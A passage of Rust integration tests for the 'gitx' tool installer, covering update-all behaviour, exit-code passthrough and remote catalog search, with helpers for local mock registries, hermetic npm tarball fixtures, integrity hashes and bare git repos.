        .stdout(predicate::str::contains(
            "Summary: 1 checked, 0 updated, 0 failed",
        ));

    assert_eq!(std::fs::read(&record_path).unwrap(), before);
}

#[cfg(unix)]
#[test]
fn update_all_without_installed_tools_prints_no_tools_installed() {
    let home = tempfile::tempdir().unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_HOME", home.path())
        .args(["update", "--all"])
        .assert()
        .success()
        .stdout(predicate::str::contains("No tools installed."));
}

#[test]
fn update_requires_either_a_tool_or_the_all_flag() {
    Command::cargo_bin("gitx")
        .unwrap()
        .args(["update"])
        .assert()
        .failure();
}

#[test]
fn update_rejects_combining_a_tool_with_the_all_flag() {
    Command::cargo_bin("gitx")
        .unwrap()
        .args(["update", "demo-tool", "--all"])
        .assert()
        .failure();
}

#[cfg(unix)]
#[test]
fn update_all_continues_after_failures_and_exits_nonzero() {
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_installed_npm_tool(home.path(), "demo-good", "npm:demo@1.2.3", "npm:demo@1.2.2");
    seed_installed_npm_tool(home.path(), "demo-broken", "npm:", "npm:x@0.0.0");
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "--all"])
        .assert()
        .failure()
        .stdout(predicate::str::contains("demo-good: updated"))
        .stdout(predicate::str::contains("demo-broken: failed:"))
        .stdout(predicate::str::contains(
            "Summary: 2 checked, 1 updated, 1 failed",
        ));
}

#[cfg(unix)]
fn seed_fully_resolved_npm_tool(home: &std::path::Path, name: &str, source: &str, pinned: &str) {
    seed_installed_npm_tool(home, name, source, pinned);
    let record_path = home.join("installed").join(format!("{name}.json"));
    let mut record: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&record_path).unwrap()).unwrap();
    record["description"] = "hermetic CLI fixture".into();
    record["entrypoint"] = "demo".into();
    record["binaries"] = serde_json::json!(["demo"]);
    std::fs::write(&record_path, serde_json::to_vec_pretty(&record).unwrap()).unwrap();
}

#[cfg(unix)]
#[test]
fn tool_exit_code_is_preserved() {
    let temp = tempfile::tempdir().unwrap();
    std::fs::write(
        temp.path().join("gitx.toml"),
        "schema = 1\nname = \"exit-test\"\nruntime = \"shell\"\nentry = \"exit.sh\"\n",
    )
    .unwrap();
    std::fs::write(temp.path().join("exit.sh"), "exit 42\n").unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["run", temp.path().to_str().unwrap(), "--yes"])
        .assert()
        .code(42)
        .stderr(predicate::str::contains("exited with status 42"));
}

const HELLO_INTEGRITY: &str = "sha512-m3HSJL1i83hdltRq0+o9czGb+8KJDKra4t/3JRlnPKcjI8PZm6XBHXx6zG4UuMXaDEZjR1wuXDre9G9zvN7AQw==";
const HELLO_SHA512_HEX: &str = "9b71d224bd62f3785d96d46ad3ea3d73319bfbc2890caadae2dff72519673ca72323c3d99ba5c11d7c7acc6e14b8c5da0c4663475c2e5c3adef46f73bcdec043";

fn assert_remote_catalog_search(
    source: &str,
    endpoint_variable: &str,
    body: &str,
    expected_source: &str,
    expected_action: &str,
) {
    let (endpoint, server) = serve_json_once(body.to_string());
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env(endpoint_variable, endpoint)
        .args(["search", "tool", "--source", source, "--details", "1"])
        .assert()
        .success()
        .stdout(predicate::str::contains(expected_source))
        .stdout(predicate::str::contains(expected_action));

    server.join().unwrap();
}

fn serve_json_once(body: String) -> (String, thread::JoinHandle<()>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let address = listener.local_addr().unwrap();
    let handle = thread::spawn(move || {
        let (mut stream, _) = listener.accept().unwrap();
        let mut request = [0_u8; 4096];
        let _ = stream.read(&mut request).unwrap();
        write!(
            stream,
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            body.len(),
            body
        )
        .unwrap();
    });

    (format!("http://{address}"), handle)
}

/// Create a bare repo holding one commit on `main` and return its file URL.
/// Panics when git is missing, so git-backed tests never pass vacuously.
#[cfg(unix)]
fn git_tool_remote(dir: &std::path::Path, manifest: &str, entry: &str, body: &str) -> String {
    let work = dir.join("work");
    let remote = dir.join("remote.git");
    std::fs::create_dir_all(&work).unwrap();
    git(&work, &["init", "--quiet", "--initial-branch=main"]);
    std::fs::write(work.join("gitx.toml"), manifest).unwrap();
    std::fs::write(work.join(entry), body).unwrap();
    git(&work, &["add", "."]);
    git(&work, &["commit", "--quiet", "-m", "init"]);
    git(dir, &["clone", "--quiet", "--bare", "work", "remote.git"]);
    format!("file://{}", remote.display())
}

fn git(cwd: &std::path::Path, args: &[&str]) {
    let output = std::process::Command::new("git")
        .current_dir(cwd)
        .args(["-c", "user.name=t", "-c", "user.email=t@t"])
        .args(args)
        .output()
        .expect("git must be installed for git-backed tests");
    assert!(
        output.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&output.stderr)
    );
}

/// A canned registry: one response per connection, 404 for unknown paths,
/// until `requests` connections were handled. Returns the requested paths.
/// Serve each route's body. `{registry}` in a body becomes this server's
/// address, so metadata can point at tarballs it also serves.
fn serve_registry(
    routes: Vec<(&'static str, Vec<u8>)>,
    requests: usize,
) -> (String, thread::JoinHandle<Vec<String>>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let address = listener.local_addr().unwrap();
    let base = format!("http://{address}");
    let routes: Vec<(&'static str, Vec<u8>)> = routes
        .into_iter()
        .map(|(route, body)| match String::from_utf8(body) {
            Ok(text) => (route, text.replace("{registry}", &base).into_bytes()),
            Err(error) => (route, error.into_bytes()),
        })
        .collect();
    let handle = thread::spawn(move || {
        let mut seen = Vec::new();
        for _ in 0..requests {
            let (mut stream, _) = listener.accept().unwrap();
            let mut request = [0_u8; 4096];
            let read = stream.read(&mut request).unwrap();
            let request = String::from_utf8_lossy(&request[..read]);
            let path = request
                .split_whitespace()
                .nth(1)
                .unwrap_or_default()
                .to_string();
            match routes.iter().find(|(route, _)| *route == path) {
                Some((_, body)) => {
                    write!(
                        stream,
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        body.len()
                    )
                    .unwrap();
                    stream.write_all(body).unwrap();
                }
                None => write!(
                    stream,
                    "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                )
                .unwrap(),
            }
            seen.push(path);
        }
        seen
    });

    (format!("http://{address}"), handle)
}

/// Claim a directory as a GitX cache the way gitx does on its first write.
fn mark_cache(cache: &std::path::Path) {
    std::fs::write(cache.join(".gitx-cache-v1"), "gitx-cache-v1\n").unwrap();
}

/// Cache `package@version` the way a resolved run leaves it: exact metadata
/// and the verified tarball, so nothing touches the network.
fn seed_cached_package(cache: &std::path::Path, package: &str, version: &str) -> String {
    seed_cached_package_with(cache, package, version, &serde_json::json!({}))
}

/// `manifest` lands in the tarball's package.json and in the metadata.
fn seed_cached_package_with(
    cache: &std::path::Path,
    package: &str,
    version: &str,
    manifest: &serde_json::Value,
) -> String {
    let tarball = demo_tarball(package, version, manifest);
    let integrity = sha512_integrity(&tarball);
    let hex: String = {
        use sha2::Digest;
        sha2::Sha512::digest(&tarball)
            .iter()
            .map(|byte| format!("{byte:02x}"))
            .collect()
    };
    let path = cache.join("npm/tarballs").join(format!("sha512-{hex}.tgz"));
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, &tarball).unwrap();
    seed_cached_metadata(cache, package, version, &integrity, manifest);
    integrity
}

fn seed_cached_metadata(
    cache: &std::path::Path,
    package: &str,
    version: &str,
    integrity: &str,
    manifest: &serde_json::Value,
) {
    let path = cache
        .join("npm/versions")
        .join(package)
        .join(format!("{version}.json"));
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    let mut metadata = serde_json::json!({
        "name": package,
        "version": version,
        "description": "hermetic CLI fixture",
        "bin": "cli.js",
        "scripts": null,
        "dependencies": null,
        "optionalDependencies": null,
        "peerDependencies": null,
        "dist": {
            // never fetched: the verified tarball is already cached
            "tarball": "http://127.0.0.1:9/unreachable.tgz",
            "integrity": integrity,
            "shasum": null,
            "fileCount": 2,
            "unpackedSize": 5
        }
    });
    if let (Some(metadata), Some(manifest)) = (metadata.as_object_mut(), manifest.as_object()) {
        metadata.extend(manifest.clone());
    }
    let body = serde_json::json!({
        "package": package,
        "version": version,
        "schema": 2,
        "cached_at": 0,
        "metadata": metadata
    });
    std::fs::write(path, serde_json::to_vec_pretty(&body).unwrap()).unwrap();
}

/// An npm tarball for `package@version`, byte-for-byte the same on every
/// call so its integrity is stable.
fn demo_tarball(package: &str, version: &str, manifest: &serde_json::Value) -> Vec<u8> {
    let mut package_json = serde_json::json!({
        "name": package,
        "version": version,
        "description": "hermetic CLI fixture",
        "bin": "cli.js"
    });
    if let (Some(package_json), Some(manifest)) =
        (package_json.as_object_mut(), manifest.as_object())
    {
        package_json.extend(manifest.clone());
    }
    let mut archive = tar::Builder::new(flate2::write::GzEncoder::new(
        Vec::new(),
        flate2::Compression::default(),
    ));
    for (path, body, mode) in [
        (
            "package/package.json",
            serde_json::to_vec(&package_json).unwrap(),
            0o644,
        ),
        ("package/cli.js", b"#!/usr/bin/env node\n".to_vec(), 0o755),
    ] {
        let mut header = tar::Header::new_gnu();
        header.set_size(body.len() as u64);
        header.set_mode(mode);
        header.set_mtime(0);
        header.set_cksum();
        archive
            .append_data(&mut header, path, body.as_slice())
            .unwrap();
    }
    archive.into_inner().unwrap().finish().unwrap()
}

fn integrity_hex(integrity: &str) -> String {
    use base64::Engine;
    base64::engine::general_purpose::STANDARD
        .decode(integrity.trim_start_matches("sha512-"))
        .unwrap()
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect()
}

fn sha512_integrity(bytes: &[u8]) -> String {
    use base64::Engine;
    use sha2::Digest;
    format!(
        "sha512-{}",
        base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(bytes))
    )
}

/// The pin `gitx install demo@1.2.3` records for the seeded package.
fn demo_pin() -> String {
    format!(
        "npm:demo@1.2.3#{}",
        sha512_integrity(&demo_tarball("demo", "1.2.3", &serde_json::json!({})))
    )
}

fn seed_installed_npm_tool(home: &std::path::Path, name: &str, source: &str, pinned: &str) {
    let records = home.join("installed");
    let bins = home.join("bin");
    std::fs::create_dir_all(&records).unwrap();
    std::fs::create_dir_all(&bins).unwrap();
    let body = serde_json::json!({
        "name": name,
        "kind": "npm",
        "source": source,
        "pinned": pinned,
        "runtime": "node",
        "integrity": sha512_integrity(&demo_tarball("demo", "1.2.3", &serde_json::json!({}))),
        "installedAt": 0
    });
    std::fs::write(
        records.join(format!("{name}.json")),
        serde_json::to_vec_pretty(&body).unwrap(),
    )
    .unwrap();
    std::fs::write(
        bins.join(name),
        format!(
            "#!/bin/sh\n# generated by gitx install; do not edit\nexec '{}' exec '{}' --yes -- \"$@\"\n",
            assert_cmd::cargo::cargo_bin("gitx").display(),
            pinned.trim_start_matches("npm:")
        ),
    )
    .unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(bins.join(name), std::fs::Permissions::from_mode(0o755)).unwrap();
    }
}
